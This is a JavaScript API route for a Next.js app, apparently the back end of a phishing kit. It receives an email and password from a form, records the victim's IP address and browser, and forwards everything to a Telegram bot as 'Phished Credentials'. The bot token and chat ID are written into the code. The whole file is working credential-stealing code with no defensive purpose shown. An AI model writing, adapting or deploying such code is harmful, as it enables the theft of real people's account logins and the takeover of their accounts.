// app/api/capture/route.js
import { NextResponse } from "next/server";

const TELEGRAM_BOT_TOKEN = "7743310454:AAFqtqWBtnKh7l1_7TXJZXLrdUpMYet8vvA"; // Replace with BotFather token
const TELEGRAM_CHAT_ID = "953654292"; // Replace with your chat ID

export async function POST(req) {
  try {
    const { email, password } = await req.json();
    const ip = req.headers.get("x-forwarded-for") || "Unknown IP";
    const userAgent = req.headers.get("user-agent") || "Unknown User-Agent";

    // Format the message
    const message = `🔴 *Phished Credentials* 🔴\n\n📧 Email: ${email}\n🔑 Password: ${password}\n🌍 IP: ${ip}\n🖥 User-Agent: ${userAgent}`;

    // Send to Telegram
    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text: message, parse_mode: "Markdown" }),
    });

    return NextResponse.json({ success: true });
  } catch (error) {
    console.error("Error sending credentials to Telegram:", error);
    return NextResponse.json({ success: false, error: "Failed to send data" });
  }
}
